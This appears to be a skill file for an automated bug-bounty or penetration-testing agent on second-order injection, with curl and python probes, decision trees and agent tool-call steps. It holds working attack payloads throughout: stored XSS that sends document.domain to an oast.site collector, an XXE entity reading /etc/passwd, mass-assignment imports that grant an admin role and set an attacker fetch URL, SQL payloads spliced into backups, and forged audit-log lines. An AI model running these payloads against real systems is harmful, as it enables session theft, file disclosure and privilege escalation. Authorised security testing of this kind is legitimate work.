---
name: second-order
aliases: ["second-order"]
category: vulnerabilities
description: "Second-order injection procedure: map every storage field to every later reader, tag payloads with unique canaries, and prove a stored value detonates in a renderer, parser, importer, exporter or scheduled job, with per-test curl and python3 probes, a decision tree, evidence bar and platform execution path."
depends_on: [xss, sql-injection, xxe, log-injection, csv-injection]
---

# Second-Order Vulnerabilities

A second-order bug is injection that lands clean in context A, where sanitization is tight, and
detonates in context B, where it is not. Write and read are separated by time, role, subsystem or
render pipeline, so source-to-sink tracing in a single request misses them.

The deliverable is a pair: the request that stored the value and the later request that made it
act. Class mechanics belong to their owners - `xss`, `sql-injection`, `xxe`, `log-injection`,
`csv-injection`. This file owns the write-to-read map, tagging, triggers, the renderer differential, and evidence
that the same bytes were at both ends.

## Ownership and boundary

This file owns the write-to-read model (every storable field, every reader, the gap between
them); tagging (one canary per field, the timeline proving storage preceded execution); the
trigger inventory (admin views, exports, PDF and email builders, imports, restores, workers,
crons, indexers, CI); the renderer differential; and stored-value bypasses (UI-hidden fields,
version fields, dynamic setters).

It does not own, and must not duplicate: stored XSS mechanics (`xss`); deferred SQL
(`sql-injection`); stored XML (`xxe`); log structure (`log-injection`); spreadsheet evaluation
(`csv-injection`); template engines and PDF/SVG parsing (`ssti`, `pdf-svg-injection`); the fetch
primitive and upload parsers (`ssrf`, `insecure-file-uploads`); import field binding and the
selector IDOR (`mass-assignment`, `bola-systematic-enumeration`); deserialization and traversal
(`insecure-deserialization`, `path-traversal-lfi-rfi`); cache behaviour (`cache-poisoning`,
`web-cache-deception`); authority and tenancy across the gap (`authority-graph`,
`cross-tenant-isolation`); blind calibration (`blind-oracle-harness`); stored AI context
(`ai-context-injection`).

## When this applies

- Any field is written now and read by a different role, service, renderer or schedule later.
- A "preview", "export", "print", "download" or "share" feature turns stored data into an artifact.
- The product has imports, restores, migrations or sync jobs that write rows without the API.
- A worker fetches a stored URL, renders a stored template or builds a stored report.
- A console, activity log, CRM export or warehouse reads customer-supplied values.
- A cache, search index or queue sits between the write and the read.

## Mechanism table

| Mechanism | Assumption that breaks | What you observe | Test |
|---|---|---|---|
| Role-separated renderer | Sanitization travels with the data | Writer input escaped; admin view not | 2 |
| Deferred execution | The request that stores is the request that acts | A callback arrives hours later or on another role's action | 9 |
| Parser split | One layer covers every later parse | Write path accepts; retrieval parser executes | 4 |
| Structured-field smuggle | A constrained field cannot carry free text | Sub-address or metadata carries the payload | 1 |
| Import bypass | The API validator is the only writer | A restore or import writes the value the API rejects | 3, 6 |
| Dynamic setter | The model source lists every writable field | An import binds a `remote_*_url` setter not in the source | 3 |
| Version-field override | Re-rendering invalidates a stale payload | A magic version field skips regeneration | 4 |
| Cross-app trust | Each app sanitizes what it reads | An embedded app renders the host's raw field | 2 |
| Display-only field | A label is not an input | A key label reaches `innerHTML` on load | 2 |
| Async consumer | A human opens the output | A bot, cron or importer is the real reader | 9 |

## Discovery signals

| # | Signal | Where to find it | Why it bites |
|---|---|---|---|
| 1 | Blind callback from an internal domain | Collector logs after spraying fields | Internal admin dashboards render customer data unescaped |
| 2 | "View PDF", "Export PDF", "Print" | Invoice, report, certificate builders | Server-side PDF engines execute script in server context |
| 3 | CSV or Excel export of user data | Admin panels, analytics, exports | Formula injection fires on open, weeks later |
| 4 | Webhook, avatar or RSS URL saved for later | Integrations, profile images, feeds | A worker fetches without the SSRF filter |
| 5 | Import (project, data, schema, spec) | Migration and import wizards | The binder accepts fields and setters the model never declared |
| 6 | Staff or team member name | Account and team settings | The name renders in activity logs and admin consoles |
| 7 | Email template using user fields | Reset, invite, digest | A raw value in a template is SSTI until proven otherwise |
| 8 | Cross-app data flow | Embedded apps reading host fields | App B trusts App A's data without sanitizing it |
| 9 | Activity log or audit trail | Admin activity, compliance audit | A batched second-order render surface read by admins |
| 10 | Backup, restore or DB import | Admin backup, migration tools | Bypasses model validation |
| 11 | URI field in open-uri or a shell | Ruby and Python importers, schema validators | `file://` collapses LFI and SSRF into one call |
| 12 | Integration wizard (OpenAPI, SAML, OAuth) | "Connect to X" setup flows | A fetch-URL feature shipped fast and missed the filters |

## Second-order injection matrix

| Input point | Storage | Trigger | Class | Impact |
|---|---|---|---|---|
| Registration name or bio | User row | Admin user list, CRM | Blind stored XSS | Admin session theft |
| Staff member name | Team row | Activity log viewed by owner | Stored XSS | Store admin takeover |
| Product type or vendor | Product row | Embedded app filter | Cross-app XSS | App-context takeover |
| Support ticket body | Ticket row | Helpdesk UI, auto-translate | Blind stored XSS | Internal tool compromise |
| Form answer in admin tool | Session row | PDF generator "View PDF" | Renderer JS to SSRF | Internal network pivot |
| API `default_branch` | Import blob | Redis cache lookup | RESP injection to RCE | Full server compromise |
| Import `remote_attachment_url` | Project export | CarrierWave URL fetch | SSRF | Cloud credential theft |
| Import `issue_ids` | Project export | Mass assign of foreign keys | IDOR by FK | Cross-project data theft |
| Import `note_html` | Project export | Cache-invalidation bypass | Stored XSS | Session theft on import |
| Username in backup SQL | Backup file | Shell interpolation of a path | Command injection | RCE |
| OpenAPI spec URL | Config field | Server-side URL fetch | SSRF | Cloud metadata exfil |
| Webhook or avatar URL | Profile row | Background fetcher | Delayed SSRF | Cloud credential theft |

## Delayed execution patterns

| Pattern | Gap | Trigger | Detection |
|---|---|---|---|
| Weekly email digest | 7 days | Cron builds and sends | Collector hit after days, tagged by field |
| PDF invoice generation | Hours to months | Admin clicks "Generate invoice" | Renderer JS reaches the collector |
| Backup restore replay | Days to years | Admin restores | Stored value bypasses validation, reaches a shell |
| Import queue processing | Minutes to hours | Worker picks the job | Dynamic setter fires the fetch |
| Audit log rendering | Permanent | Admin reviews activity | Stored XSS on the activity page |
| Nightly report builder | 24 hours | Cron runs report SQL | Deferred SQL on stored values |
| CI pipeline | Minutes | Push or tag triggers a build | Branch name reaches a shell |
| Search reindex | Hours | Indexer cron | Scripted field executes stored payload |

## Write-to-read inventory

**Write to read pairs:** registration name or bio to admin user list, CSV export, dashboards;
profile email to reset template, mail envelope, support auto-fill; upload filename to file
listing, archive index, quarantine report; ticket body to helpdesk UI, auto-translate, analytics;
device name to push, SMS, audit log; webhook or avatar URL to background fetcher, image proxy, RSS
sync; comment to moderation queue, sentiment service, weekly digest; shared document to PDF
export, print preview, email-to-a-friend.

**Renderers that bite:** headless Chrome or Puppeteer (PDF, screenshot; script runs, `file://`
often enabled); wkhtmltopdf, WeasyPrint, pdfkit (legacy, no sandbox); mail templates in Jinja2,
Handlebars, Twig, Velocity (SSTI until proven otherwise); spreadsheet exports (formulas fire in
the client later); markdown-to-HTML pipelines bypassing the DOM sanitizer; SVG renderers retaining
`<script>`.

**Asynchronous sinks:** cron, Celery or Sidekiq workers, batch imports, nightly reports;
replication to a warehouse; a queue consumed downstream; a search indexer with scripted fields; CI
reading repository metadata into a shell.

## Probe harness

Tag every write; date every read. `store()` and `read()` keep both ends addressable, and every
payload carries a field tag plus a collector host so a later hit names its own origin.

```python
import json, urllib.error, urllib.request

T = "https://target.example"
COOKIE = "session=REDACTED"
UID = "7f3a2c"

def store(path, body, method="PATCH"):
    req = urllib.request.Request(T + path, data=json.dumps(body).encode(), method=method,
        headers={"Content-Type": "application/json", "Cookie": COOKIE})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(20000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(20000).decode("utf-8", "replace")

def read(path, method="GET", cookie=None):
    req = urllib.request.Request(T + path, method=method,
        headers={"Cookie": cookie or COOKIE})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(200000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(200000).decode("utf-8", "replace")

def tag(field):
    return "OBS-%s-%s" % (UID, field)
```

1. One unique tag per field: a callback without a field name is a wasted day.
2. Record write, trigger and callback time; without the three, storage is unproven.
3. Never store one payload in two fields, and keep the raw stored value for the evidence bar.

## Test 1: Field inventory and canary tagging

Inventory phase: every writable field gets a tag in the first hour, because slow readers surface
later. The read-back proves storage, not rendering; rendering is Test 2.

```bash
T="https://target.example"; U="7f3a2c"

for f in display_name bio website company device_name; do
  curl -sS -b jar.txt -X PATCH "$T/api/profile" -H 'Content-Type: application/json' \
    -d "{\"$f\":\"OBS-$U-$f <img src=https://$f.$U.oast.site/x>\"}" \
    -o /dev/null -w "$f %{http_code}\n"
done
curl -sS -b jar.txt "$T/api/profile" | grep -o 'OBS-7f3a2c[^"]*' | head -10
```

```python
fields = {"display_name": "name", "bio": "bio", "website": "url", "company": "org"}
for field, label in fields.items():
    payload = tag(label) + ' <img src=https://%s.%s.oast.site/x>' % (label, UID)
    print(field, store("/api/profile", {field: payload})[0])

me = json.loads(read("/api/profile")[1])
print("read back", {k: str(v)[:70] for k, v in me.items() if "OBS-" in str(v)})
```

- Value read back verbatim: storage is confirmed; now find every reader of that field.
- Value read back escaped or stripped: the API is not the raw store. Check the export, the admin
  view and the model rows before calling it sanitized.
- Value absent from your own read may still be stored for another role; check `traffic_get` for
  both shapes. Metadata carriers (image captions, document titles, EXIF) are fields too: a caption
  decoded on output is the same class as a profile name.

## Test 2: Blind stored XSS and renderer mapping

One payload per context, and one render path per test. The point is not the alert; it is the
reader that executes on a different origin, role or client.

```bash
T="https://target.example"; U="7f3a2c"

# Attribute and text contexts first; the payload waits for a reader.
curl -sS -b jar.txt -X PATCH "$T/api/profile" -H 'Content-Type: application/json' \
  -d "{\"display_name\":\"\\\"><img src=x onerror=\\\"fetch('https://xss.$U.oast.site/'+document.domain)\\\">\"}" \
  -o /dev/null -w 'write %{http_code}\n'

# Trigger every reader you can reach as yourself, then as the admin test account.
for p in /admin/users /settings/team /activity /api/exports/users.csv; do
  curl -sS -b adminjar.txt -o "r-$(basename "$p")" -w "$p %{http_code} %{size_download}\n" "$T$p"
done
grep -oE 'onerror|oast\.site|<img' r-* 2>/dev/null | head
```

```python
# Same value, two readers: compare stored bytes with each rendered view.
payload = '"><img src=x onerror="fetch(\'https://xss.%s.oast.site/\'+document.domain)">' % UID
print("write", store("/api/profile", {"display_name": payload})[0])
stored = json.loads(read("/api/profile")[1]).get("display_name")
print("stored verbatim", stored == payload, repr(stored)[:90])

for path in ("/api/profile", "/admin/users", "/activity"):
    st, body = read(path, cookie="session=ADMIN-REDACTED")
    print(path, st, "raw img", "<img" in body, "encoded", "&lt;img" in body, "collector", "oast.site" in body)
```

- Raw in the admin or activity view, encoded in your own: that is the second-order finding. `xss`
  owns the payload and browser impact; this file supplies the write and the reader.
- Encoded everywhere reachable: try the export, PDF and email readers before closing.
- Payload survives only in a display-only field (key label, column name, widget title): the field
  is still an input; a config import or share feature makes it cross-user.
- A callback from a headless user-agent is a server-side renderer, not a browser: route to Test 5
  and `pdf-svg-injection`. Blind or not, the reader must be named by URL or role.

## Test 3: Import, mass assignment and dynamic setters

The import binder is the classic second writer: it accepts fields, nested objects and gem-defined
setters the API and the model source never mention.

```bash
T="https://target.example"

# Manifest first: declare the fields you intend to bind.
curl -sS -b jar.txt -X POST "$T/api/imports" -H 'Content-Type: application/json' \
  -d '{"name":"OBS-7f3a2c","visibility":"private","issue_ids":[1,2,3],
       "remote_attachment_url":"https://attacker.oast.site/fetch","role":"admin"}' | head -c 500

# Then the archive path, which may run a different binder.
curl -sS -b jar.txt -F "file=@export.zip;type=application/zip" "$T/api/imports" | head -c 400
curl -sS -b jar.txt "$T/api/imports/latest" | head -c 600
```

```python
base = {"name": tag("proj"), "visibility": "private"}
graft = {"issue_ids": [1, 2, 3], "user_id": 1, "role": "admin",
         "remote_avatar_url": "https://a.oast.site/avatar"}
for label, body in (("control", base), ("graft", dict(base, **graft))):
    st, out = store("/api/imports", body, method="POST")
    print(label, st, [k for k in graft if k in out], out[:160])

# Read back what actually bound: the response is not the row.
st, out = read("/api/projects/latest")
print("stored", st, "role" in out, "remote" in out, "user_id" in out)
```

- A graft field in the stored row although the UI never sends it is `mass-assignment`; this file
  adds the import-to-later-read path.
- `remote_*_url` bound and fetched by a worker is the dynamic setter: enumerate the instance's
  actual method set, not the model source. The fetch primitive is `ssrf`.
- Foreign-key arrays (`issue_ids`, `user_ids`) are cross-object reads: `bola-systematic-enumeration`
  owns the selector, this file owns the deferred read after import.
- Import response 200 with nothing bound is a signal: the binder is selective; borrow fields from
  sibling update flows and retry.
- An import carrying `template` or `default_branch` changes every later project: instance-wide.

## Test 4: Re-parse on read

A filter at the write parser does not protect a second parser that reads the same bytes. Store a
document, then read it through every retrieval and rendering path.

```bash
T="https://target.example"

# Store an entity payload through the write path.
python3 - <<'PY'
xml = ('<?xml version="1.0"?><!DOCTYPE doc [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
       '<doc><title>&x;</title><body>OBS-7f3a2c</body></doc>')
open("stored.xml", "w").write(xml)
PY
curl -sS -b jar.txt -X POST "$T/api/documents" -H 'Content-Type: application/xml' \
  --data-binary @stored.xml -o create.json -w 'write %{http_code}\n'
curl -sS -b jar.txt "$T/api/documents/1042?format=rendered" | head -c 600

# Version-field bypass: set the field the regeneration predicate reads.
curl -sS -b jar.txt -X PATCH "$T/api/documents/1042" -H 'Content-Type: application/json' \
  -d '{"cached_markdown_version":917504,"body":"![x](https://a.oast.site/render)"}' \
  -o /dev/null -w 'version write %{http_code}\n'
```

```python
xml_control = '<?xml version="1.0"?><doc><t>OBS-7f3a2c</t></doc>'
xml_payload = ('<?xml version="1.0"?><!DOCTYPE doc [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
               '<doc><t>&x;</t><b>OBS-7f3a2c</b></doc>')
for label, body in (("control", xml_control), ("payload", xml_payload)):
    st, out = store("/api/documents", body, method="POST")
    print("write", label, st, out[:120])

st, rendered = read("/api/documents/1042?format=rendered")
print("rendered", st, "passwd", "root:" in rendered, "canary", "OBS-7f3a2c" in rendered)
print("raw", read("/api/documents/1042")[1].count("DOCTYPE"), "doctype copies kept")
```

- Write rejects `DOCTYPE` but retrieval returns entity content: the front-door filter is not the
  reader's filter; `xxe` owns parser mechanics. A blind callback with no body change means find
  the reflecting reader before calling it file read.
- Version fields (`cached_markdown_version`, render counters, ETags, `revision`) can skip
  regeneration and serve a stale payload; trace every field the predicate reads.
- A stored template that is re-rendered on read is `ssti`; a stored query re-executed by a report
  job is `sql-injection`. This file proves the storage precedes the execution.

## Test 5: PDF, email and export renderers

The artifact is the evidence. Generate it yourself from the stored value, then read the artifact,
not the API response.

```bash
T="https://target.example"

# Store HTML in a field that appears in the generated artifact.
curl -sS -b jar.txt -X PATCH "$T/api/profile" -H 'Content-Type: application/json' \
  -d '{"display_name":"<svg/onload=document.write(document.location)>"}' \
  -o /dev/null -w 'write %{http_code}\n'

for f in pdf html txt; do
  curl -sS -b jar.txt -o "proof.$f" -w "$f %{http_code} %{size_download}\n" \
    "$T/api/reports/1042?format=$f"
done
grep -c 'svg' proof.html; pdftotext proof.pdf - 2>/dev/null | head -5
```

```python
import re

for fmt in ("html", "txt", "md"):
    st, body = read("/api/reports/1042?format=" + fmt)
    print(fmt, st, "raw svg", "<svg" in body, "escaped", "&lt;svg" in body,
          "collector", "oast.site" in body, "url echoed", "target.example" in body)

```

- Raw markup in the artifact means the renderer executes stored script: `pdf-svg-injection` owns
  the engine and `xss` owns session impact.
- A URL rendered into the artifact that the client could not know (internal hostname, file path)
  is renderer-side SSRF: `ssrf` owns the fetch, this file owns the stored value.
- Email templates from stored fields share the shape; template evaluation is `ssti`, a clean
  `{{name}}` is a control. Export renderers differ per format: raw in markdown and escaped in HTML
  is the differential that makes the finding.

## Test 6: Backup, restore and replay

The restore path writes rows without the model, the API or its validators. It is the highest-value
second writer on any mature product.

```bash
T="https://target.example"

# Export a backup, inspect the raw row format, then restore it unchanged first.
curl -sS -b admin.txt -o backup.zip "$T/api/admin/backup"
unzip -p backup.zip users.csv | head -3

# Restore the untouched backup as a control.
curl -sS -b admin.txt -F "file=@backup.zip;type=application/zip" \
  "$T/api/admin/restore" -o restore.json -w 'restore %{http_code}\n'
```

```python
import io, zipfile

# Control row vs payload row: the same field the write path validates.
control = "tester@example.test"
payload = "OBS-7f3a2c'||(select pg_sleep(0))||'"
print("write path control", store("/api/profile", {"email": control})[0])
print("write path payload", store("/api/profile", {"email": payload})[0])

# Restore the row format directly: edit the backup member, re-zip, upload.
src = zipfile.ZipFile("control.zip")
out = zipfile.ZipFile("payload.zip", "w")
for item in src.infolist():
    data = src.read(item.filename)
    if item.filename.endswith(".csv"):
        data = data.replace(control.encode(), payload.encode())
    out.writestr(item, data)
out.close()
print("restored", store("/api/admin/restore", {}, method="POST")[0])
```

- A payload rejected by the API but accepted by restore proves the validator is not the boundary:
  route the execution to the class owner (`sql-injection`, `command-injection`, `ssti`).
- A path or username interpolated into a shell during restore (backtick, `system`, `gzip`) is
  `command-injection`; this file proves the stored value reached the restore path.
- Replay into another tenant is `cross-tenant-isolation`; restore is destructive, so use an
  isolated instance and record the control restore before any payload restore.

## Test 7: Logs and audit trails

A stored field that becomes log structure forges entries that admins, SIEM rules and compliance
readers trust. `log-injection` owns the forging mechanics; this file proves the stored value
reaches the log line later.

```bash
T="https://target.example"

curl -sS -b jar.txt -X PATCH "$T/api/profile" -H 'Content-Type: application/json' \
  -d '{"display_name":"OBS-7f3a2c\n2026-01-01 00:00:00 INFO admin granted role=admin"}' \
  -o /dev/null -w 'write %{http_code}\n'

# Later reader: the audit view, the download, and the raw log endpoint if exposed.
for p in /api/admin/audit?limit=5 /api/admin/audit.csv /api/admin/logs?limit=5; do
  curl -sS -b admin.txt -o "log-$(basename "$p")" -w "$p %{http_code}\n" "$T$p"
done
grep -oE 'role=admin|OBS-7f3a2c' log-* | head
```

```python
payload = "OBS-%s\n2026-01-01 00:00:00 INFO admin granted role=admin" % UID
print("write", store("/api/profile", {"display_name": payload})[0])

for path in ("/api/admin/audit?limit=5", "/api/admin/audit.csv"):
    st, body = read(path, cookie="session=ADMIN-REDACTED")
    lines = [line for line in body.splitlines() if "OBS-" in line or "role=admin" in line]
    print(path, st, "injected lines", len(lines), lines[:2])
```

- A forged entry that reads as a real grant or a real user action is the finding: `log-injection`
  owns the structure proof, this file owns the write that stored it.
- The audit table rendering the stored name unescaped is `xss`; the log file containing two lines
  is `log-injection`. Separate findings, separate mechanisms.
- CSV audit exports add a column-injection angle (`csv-injection`); never forge entries in a live
  audit trail beyond a single tag, because the value is the mechanism, not the noise.

## Test 8: Export round trip

A value that survives a store, an import and a later export is second-order even when the first
export was clean. `csv-injection` owns evaluation and dialects; this test only proves the value
reached the later file.

```bash
T="https://target.example"

# Write a harmless formula, then read the later export as the admin role.
curl -sS -b jar.txt -X PATCH "$T/api/profile" -H 'Content-Type: application/json' \
  -d '{"display_name":"=1+1"}' -o /dev/null -w 'write %{http_code}\n'
curl -sS -b admin.txt -o later.csv "$T/api/admin/reports/users?format=csv"
grep -n '=1+1' later.csv | head -2

# Round trip: import the exported file back and export again.
curl -sS -b admin.txt -F "file=@later.csv;type=text/csv" "$T/api/admin/imports" \
  -o /dev/null -w 'import %{http_code}\n'
curl -sS -b admin.txt -o again.csv "$T/api/admin/reports/users?format=csv"
```

```python
import csv, hashlib, io

def cells(path):
    raw = open(path, "rb").read()
    print(path, "bytes", len(raw), "sha256", hashlib.sha256(raw).hexdigest()[:16])
    return list(csv.reader(io.StringIO(raw.decode("utf-8-sig", "replace"))))

rows = cells("later.csv")
hits = [(r, c, v[:40]) for r, row in enumerate(rows) for c, v in enumerate(row) if v[:1] in "=+-@"]
print("formula cells", hits[:5])
print("round trip again", cells("again.csv")[:2])
```

- The cell survives to the later export: the storage path is second-order; `csv-injection` owns
  the evaluator, the prefix bypasses and the victim model.
- A redacted UI field arriving unredacted in the export is a different bug: `search-indexing-acl`
  or `mass-assignment` owns it.
- The spreadsheet is opened by an analyst, a scheduler or a robot: name the consumer, because it
  sets the severity. Import-then-export proves the value survives a second writer.

## Test 9: Asynchronous triggers and timing

Most second-order findings are gated by a schedule. The work is to trigger every asynchronous
reader you can reach, then correlate times.

```bash
T="https://target.example"

# Trigger async readers directly; every one is a future render surface.
for p in /api/reports/weekly/run /api/digests/preview /api/search/reindex /api/exports/run; do
  curl -sS -b admin.txt -X POST "$T$p" -w "$p %{http_code}\n" -o /dev/null
done

```

```python
import datetime

timeline = []
def mark(what):
    timeline.append((datetime.datetime.utcnow().isoformat(timespec="seconds"), what))
    print(timeline[-1])

mark("canary written to display_name")
mark("admin view triggered")
mark("weekly digest and reindex triggered")
print("revisit collector at +5m, +1h, +24h, +7d; a hit names its field tag")
```

- A callback after the trigger and not before is the delayed-execution proof; keep the collector
  log, the trigger request and the write request as three pieces of evidence.
- No callback inside the window is not a negative yet: crons run on schedules the product does not
  advertise. Record the reopen condition and the time you checked.
- Digest features mail real recipients: preview into your own test account only. CI and search
  indexers read metadata on push or cron, so they are asynchronous readers too.

## Defense-bypass pairs

| Defense | Bypass | Real pattern |
|---|---|---|
| Input sanitization on registration | The admin panel uses another engine or no escaping | Customer form sanitized, dashboard not |
| Import attribute blocklist | A gem-defined dynamic setter not in the blocklist | CarrierWave's `remote_*_url` slips through |
| Model validates the username format | A restore writes SQL directly and skips the model | Backtick interpolation of an unsanitized name |
| Cache invalidation on markdown change | Set the version field to the magic value | Imported HTML survives without regeneration |
| Patch on one import cache class | Find an alternate call path that does not use the patched class | Variant sink in the same feature |
| JSON schema `format: uri` validation | `file://` passes URI validation and reads local files | open-uri handles both schemes in one call |
| Public app sanitizes product fields | The embedded app reads the same field without sanitizing | Cross-app trust boundary violation |
| Main login page rate limited | The fallback page after a failed confirmation is not | State confusion reaches an unprotected template |

## Chain to impact

- **Blind stored XSS to admin takeover.** A customer field renders in an internal admin dashboard
  on a corporate domain; the low-privilege writer never sees it, the admin session is the impact.
- **Import mass assignment to mass data theft.** `issue_ids` binds foreign keys, then sequential
  enumeration reads across every project; owner `bola-systematic-enumeration`.
- **Cache-path injection to RCE.** A branch name stored by import reaches a cache key, the cache
  protocol deserializes it, and the instance executes; owner `insecure-deserialization`.
- **Import path traversal to SSH RCE.** A `path` parameter writes an authorized key with a command
  directive; the next SSH connection executes; owner `path-traversal-lfi-rfi`.
- **PDF renderer to cloud credentials.** Stored HTML executes in server context, reaches the
  metadata endpoint, and the renderer's role is the impact; owner `ssrf`.
- **Injected service template to instance-wide exfiltration.** An import with `template: true`
  gives every new project the attacker's service.
- **Activity-log XSS to privilege escalation.** A low-privilege member name renders in a log the
  store admin reads.
- **open-uri to arbitrary file read.** An import URI field passes schema validation and `file://`
  reads the host filesystem; owner `path-traversal-lfi-rfi`.

The chain is only as strong as the reader you can name. "An admin might view it" is a lead;
"the activity page renders the member name raw and the admin session is on the corporate domain"
is a finding.

## Decision tree

Walk top to bottom and stop at the first branch that answers.

1. **Is the value stored and read by anyone other than the request that wrote it?** If no, this
   class is not here; the bug is in the single request.
2. **Who reads it?** Same role, another role, a worker, a renderer, a scheduler, another tenant.
   The reader decides the owner and the ceiling.
3. **Does the rendered or parsed form differ from the stored form?** Diff both; an escaping,
   decoding or parsing difference is the second-order window.
4. **Does the reader execute or re-parse?** HTML or JS in a renderer is `xss`; a stored parse is
   `xxe`, `ssti` or `sql-injection`; a log line is `log-injection`.
5. **Can the write path be bypassed?** Import, restore, bulk update, sync or a version field. The
   weaker writer is the entry point.
6. **Is the reader asynchronous?** Cron, digest, queue, reindex, CI. Trigger what you can, record
   the timeline, set the reopen time.
7. **Can the value reach a third party?** Share, invite, export, embedded app: that turns
   self-XSS into a finding and supplies the victim.
8. **Is the artifact safe to open?** PDFs, CSVs and exports go to an isolated host; never open an
   untrusted artifact on a production workstation.
9. **Can the chain reach an impact owner without state change?** One bounded read, then hand off.

## Validation

1. Show the write request that stored the exact bytes: method, path, body, account, timestamp.
2. Show the stored value as the server returns it - API read, export row or database evidence.
3. Show the later reader request and its response or artifact containing the same bytes.
4. Name the trigger: role, schedule, queue name or artifact generation, with times for both ends.
5. Show a control: a benign value in the same field travels the same path and stays inert.
6. Prove reproducibility: write, trigger and observe twice; a one-off is a cache artifact until
   repeated. For deferred bugs, state the time window and how the callback was attributed.

## False positives

- **Reflection in your own response.** The write and the read in the same request is first-order,
  not this class.
- **Self-XSS with no third-party reader.** You rendering your own stored value is not a finding
  until another identity or a shared artifact reads neither-cleansed bytes.
- **Escaped everywhere.** A value stored and encoded at every reader is a control; record it.
- **The callback is your own preview.** Your browser, editor or reviewing proxy can fetch the
  URL; the reader must be the target's renderer or worker. A callback with no execution proves an
  SSRF primitive, not stored XSS; name the actual class.
- **A one-time render.** A value that fires only in your own stale tab is a cache artifact until
  a second identity reproduces it.
- **The parser rejected the payload.** A `DOCTYPE` error at the write path says nothing about the
  retrieval parser; test the reader before closing.
- **Import 200 with nothing bound.** The response is not the row; read the object back.
- **A model claim in an AI reader.** The assistant saying it read the document is not a leak; the
  content or a path is.
- **A store that turns out to be a search index.** Identical hits across identities need content
  the second identity could not produce; route to `search-indexing-acl` otherwise.

## Evidence bar

| Artefact | What it must show | Source |
|---|---|---|
| Write | Method, path, body, account, timestamp, exact bytes | `traffic_search`, `traffic_get` |
| Storage and reader | Value returned verbatim, then the later request or artifact with the same bytes | API read, export, `traffic_get` |
| Trigger | Role, schedule, queue or action that fired the reader | Request log, product UI |
| Callback | Collector hit with `remote_addr` and user-agent naming the reader | `oob_hits` |
| Control | Benign value through both ends, inert | Paired requests |
| Persistence | Second write-trigger-observe cycle repeats | Two timestamped cycles |

A finding needs the write, the storage, the reader and the control. A callback alone is a lead; a
stored value with no named reader is a hypothesis. Store write and reader as traffic refs with
roles `baseline` and `proof`; the benign pair is `verification`. Keep the collector log as text in
the report, never a live payload URL against production.

## Platform execution path

1. `chain-building` `vulnclass="second-order"` for the chain skeleton and proof bar; `text`
   when the name does not resolve.
2. `program_intel` `action="list"` then `action="detail"` with `platform` and `handle` for scope,
   payability and exclusions (internal callbacks, background jobs, exports); `action="scope"` for
   each host the write and the reader live on.
3. `obsidra_test_account` `action="plan"`; `action="register"` `max_accounts=2` for writer and
   admin reader; `action="list"` `reveal=true` only for replay; `action="email_check"`
   `subject_contains`; `action="delete"` at the end.
4. `oob_create` with `purpose` (the field name) and a short `ttl_minutes`; check `configured`.
   `oob_hits` with `token`, `after_id`, `wait_seconds`; quote `remote_addr`, `user_agent`, path.
5. `traffic_search` `host` for the write route and again for the reader (`/admin`, `export`,
   `render`, `preview`, `digest`, `report`, `import`, `restore`) or `body_contains` for the
   canary; `traffic_get` `id`; `traffic_blob` `hash` if truncated. This joins both ends.
6. `js_pipeline` on the admin bundle or export route when the reader is client-side; search for
   the field name, the render route and the template engine.
7. `browser_session` `open`/`navigate` with `lease_id` for the role-gated reader, `download` for
   the artifact, `screenshot` when only the page shows execution, `har` for the transcript.
8. `insert_assets` one `endpoint` asset per route (write and reader) with `url`, upper-case
   `method`, `params`; one `service` asset for the worker, renderer or scheduler proved.
9. `record_fact` once per verdict (`summary`, `detail` field/storage/reader/trigger with times,
   `evidence`, `confidence`); negatives in `facts[]` with the reopen condition.
10. `report_finding` with the routed `vulnclass`, `name` class plus field and reader (96
    characters), `severity`, `summary`, `evidence`, `description`, `impact`, `remediation`,
    `asset_ids`, `intent_id`, `traffic_refs` (`baseline`, `proof`); `bind_finding_traffic`;
    `get_finding_traffic` then `update_finding_report` with `evidence_version`; `list_findings`
    first; `set_finding_triage`; `honeypot_check` on a strange reader.
11. Hand off with both traffic refs and the owner skill; the owner proves the class mechanics.

## Corpus basis

| Id | What it establishes here |
|---|---|
| `synack-020` | XXE blocked at the front door, but stored HTML-encoded XML was re-parsed on retrieval where the parser was not hardened; blind became file read when retrieval reflected. Basis of Test 4. |
| `synack-004` | Image IPTC metadata survived upload validation and was decoded into an HTML attribute on render; data inside the file was the injection. Basis of metadata carriers. |
| `synack-038` | A blacklist of named handlers and a contiguous-tag WAF signature were bypassed, and the stored payload rendered unencoded. Basis of the renderer mapping. |
| `synack-057` | A regex-validated email field stored a free-text sub-address and rendered it to a third party on an invitation page. Basis of cross-user delivery. |
| `synack-055` | Stored HTML injection in an internal app and a calendar field forced authentication from a domain user. Basis of enumerating every renderer, including mail. |
| `synack-068` | A display label nobody threat-modelled reached `innerHTML`, fired on every login, and config import made it cross-user. Basis of display-only fields. |
| `synack-007` | A stored field rendered server-side to PDF executed script, reached an internal host, and used the PDF as exfil. Basis of Test 5. |
| `synack-023` | An uploaded container made a media pipeline fetch arbitrary URIs, and the artifact showed the contents. Basis of inspect-the-artifact. |
| `given-005` | One retired surface yielded a second, separately reported bug when re-walked with another class. Basis of re-walking every field. |
| `synack-036` | An update endpoint validated fields it knew and accepted a password field the UI never sent, beside an IDOR selector. Basis of Test 3. |
| `synack-009` | Authorisation enforced at a different layer than the caller talks to: the UI hid fields, sub-paths skipped checks. Basis of the form as a suggestion. |

## Boundary and handoff

| Question | Owner |
|---|---|
| Stored XSS payloads, contexts, sanitizers, session impact | `xss` |
| Deferred SQL: oracles, extraction, injection mechanics | `sql-injection` |
| Stored XML, entities, file read | `xxe` |
| Log line structure, forging, SIEM re-parse | `log-injection` |
| Spreadsheet formula evaluation and dialects | `csv-injection` |
| Template detection and evaluation | `ssti`; PDF and SVG parsing: `pdf-svg-injection` |
| The fetch primitive after a stored URL | `ssrf` |
| Upload parser and validation mechanics | `insecure-file-uploads` |
| Field binding on an import or update | `mass-assignment` |
| The selector IDOR that carries the write | `bola-systematic-enumeration` |
| Deserialization, traversal, cache | `insecure-deserialization`, `path-traversal-lfi-rfi`, `cache-poisoning` |
| Authority across the write-read gap | `authority-graph` |
| Blind-channel calibration after the first callback | `blind-oracle-harness` |
| Stored context the agent reads | `ai-context-injection` |

This file keeps the write-to-read model, the tagging discipline, the trigger inventory and the
